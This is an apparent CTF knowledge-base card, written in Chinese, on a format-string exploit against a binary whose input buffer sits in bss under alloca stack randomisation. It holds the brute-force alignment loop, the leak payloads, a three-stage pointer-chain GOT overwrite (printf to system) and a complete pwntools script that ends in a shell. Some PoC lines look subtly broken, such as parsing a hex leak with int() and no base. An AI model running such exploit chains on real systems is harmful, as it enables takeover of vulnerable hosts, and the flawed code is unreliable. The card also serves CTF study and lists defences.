---
id: ctf-pwn-fmtstr-bss-alloca-brute-pointer-chain-indirect-write
title: 格式化串在 bss + alloca 随机挪栈：爆破栈布局后用「指针链」三步间接写，%20$hhn/%21$hn 把 printf@got 改成 system
type: scenario
domain: ctf
path: ctf/pwn
technique: fmtstr-bss-alloca-brute-pointer-chain-indirect-write
tags:
- ctf
- pwn
- format-string
- bss
- alloca
- bruteforce
- pointer-chain
- got-overwrite
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-18'
updated: '2026-12-19'
verification:
  verified_by: V1385
  verified_at: '2026-12-19T12:47:11+08:00'
  notes: 已对照原文 exp 核对 alloca 表达式、637 爆破、算式与 payload1/2/3（30/31/85/87/20/21 号参数）一致；卡内无题名/平台名；dedup 仅命中自身；未实机复现
url: /docs/ctf/pwn/ctf-pwn-fmtstr-bss-alloca-brute-pointer-chain-indirect-write/
draft: false
kb_aliases:
- 格式化串在 bss
- alloca 随机栈爆破
- 格式化字符串指针链间接写
- '%n$n 指针链'
- 栈上指针槽三级跳改 GOT
---

## 一句话结论

格式化串读进 bss（不在栈上，没法把目标地址塞进参数表），且 `alloca(16 * (((buf & 0x3039u) + 30) / 0x10))` 让 esp 每次随机下移（0x10~0x50/0x10x0/0x20x0/0x30x0 之间），栈布局每次不同：先循环爆破进程直到 `%43$p` 的值以 `637` 结尾（即 `__libc_start_main+247` 落在 43 号），泄漏 libc 与栈地址后，利用栈上现成「指针指向指针」的槽位做三步**指针链间接写**，最终用 `%20$hhn`、`%21$hn` 把 printf@got 改成 system，再发 `/bin/sh`。

## 原理

- **格式化串在 bss**：`read(0, buf, 0x1000)` 后 `printf(buf)`，buf 在 bss —— 格式串本身不在栈上，输入的地址不会出现在 printf 参数表里；要用栈上已有的指针槽。
- **alloca 随机挪栈**：`v3 = alloca(16 * (((buf & 0x3039u) + 30) / 0x10))`，buf 是随机值 → 分配量随机（0x10、0x20…0x50、0x1010…、0x2010…、0x3010…之一），`sub esp, eax` 后 printf 看到的栈布局每次不一样 → 偏移得先对齐。
- **爆破对齐**：循环起进程发 `%43$p#%30$p`，只收 `%43$p`；若其低 3 位是 `637`（对应 `__libc_start_main+247`）就说明这局栈布局与调试时分析的一致，break；否则换下一个进程。
- **泄漏**：`%43$p` 给 libc；`%30$p` 给栈地址（指向环境变量的指针），记 leak_stack。
- **指针链间接写**：若第 A 个参数是「指向栈槽 B 的指针」而 B 的内容又是一指针 C，那么 `%A$hn` 写的就是 B 处保存的指针值（可改 C 的落点）——即通过改参数槽内容来「造」出新的可写参数。三步：
  1. `%30$hn` / `%31$hn` 把 85、87 号参数槽（原本指向环境串/argv）改写为指向 `leak_stack-0x10c` / `leak_stack-0x108` 的两个空栈槽；
  2. `%85$hn` / `%87$hn` 再把 `printf_got` 和 `printf_got+2` 写进这两个栈槽；
  3. 此时 20 号参数 = `printf_got+2`、21 号 = `printf_got`，用 `%20$hhn` 写 system 的第 3 字节、`%21$hn` 写 system 的低 16 位 → printf@got = system。
- **收尾**：循环里再 `read` 进来的 `/bin/sh\0` 被 `printf("/bin/sh")` 调用 → system("/bin/sh") → shell。

## 触发条件

- 用户输入作 printf 格式串，但缓冲区不在栈上（bss/堆）。
- 栈布局不稳定（alloca/随机栈扰动）或偏移未知，需要爆破对齐。
- 栈上存在「指针 → 指针」的现成槽位可用于间接写。
- Partial RELRO（got 可写）、有 libc 泄漏。

## 利用步骤

1. 循环 `p = process(...)`: 发 `%43$p#%30$p`，看首段是否以 `637` 结尾；不是则重开。
2. `leak_libc = int(%43$p) - 247` → libc_base；`leak_stack = int(%30$p)`。
3. `stack1 = leak_stack - 0x10c`，`stack2 = leak_stack - 0x108`。
4. payload1：`%{stack1&0xffff}c%30$hn` + `%{4}c%31$hn` + 标记；
   payload2：`%{printf_got&0xffff}c%85$hn` + `%{2}c%87$hn` + 标记；
   payload3：`%{(system>>16)&0xff}c%20$hhn` + `%{(system&0xffff)-(system>>16&0xff)}c%21$hn` + 标记。
5. 每段间用标记字符串 sync；最后发 `/bin/sh\x00` → shell。

## PoC

```python
from pwn import *
elf = ELF('./chall')
libc = ELF('./libc.so.6')     # 用题目自带 libc

while True:
    p = process('./chall')
    p.sendline('%43$p#%30$p')
    data = p.recvuntil('#', drop=True)
    if data[-3:] == b'637':          # __libc_start_main+247 落在 43 号
        break
    p.close()

libc_base = int(data, 16) - 247 - libc.symbols['__libc_start_main']
system = libc_base + libc.symbols['system']
printf_got = elf.got['printf']
leak_stack = int(p.recv().strip())
stack1, stack2 = leak_stack - 0x10c, leak_stack - 0x108

payload1 = b"%{}c%{}$hn".format(stack1 & 0xffff, 30) + b"%{}c%{}$hn".format(4, 31) + b'1111'
p.sendline(payload1)
payload2 = b"%{}c%{}$hn".format(printf_got & 0xffff, 85) + b"%{}c%{}$hn".format(2, 87) + b'2222'
p.recvuntil(b'1111\n'); p.sendline(payload2)
payload3 = b"%{}c%{}$hhn".format(system >> 16 & 0xff, 20) + \
           b"%{}c%{}$hn".format((system & 0xffff) - (system >> 16 & 0xff), 21) + b'3333'
p.recvuntil(b'2222\n'); p.sendline(payload3)
p.recvuntil(b'3333\n'); p.sendline(b'/bin/sh\x00')
p.interactive()
```

## 变体与关联

- 关联：[[ctf-pwn-amd64-fmtstr-pie-libc-leak-onegadget-exit-got]]（fmtstr 在栈上时可直接把地址贴尾部）、[[binary-pwn-format-string-n-magic-overwrite-got-hijack-fmtstr-payload]]。
- 变体：bss 中格式串格式也可配合 `%s` 任意读；alloca 的随机量固定时不用爆破；指针链也可用于写 `__free_hook` / `__malloc_hook`。
- 边界：布局爆破依赖 `%43$p` 的特征位；栈上找不到可链的指针槽时需其他原语；不同 libc 的 `__libc_start_main` 偏移要相应调整。
- 置信度：原文思路与 exp 一致，但偏移（30/31/85/87/20/21）依赖具体编译与那一次布局，本卡 confidence=medium。

## 检测与防御

- 防御：`printf("%s", buf)`；Full RELRO；ASLR 之外，别用 alloca 做“伪随机”布局（不影响安全本意）。
- 检测：输入含 `%…$p` 探针、`%…c%…$hn` 写入的格式串。
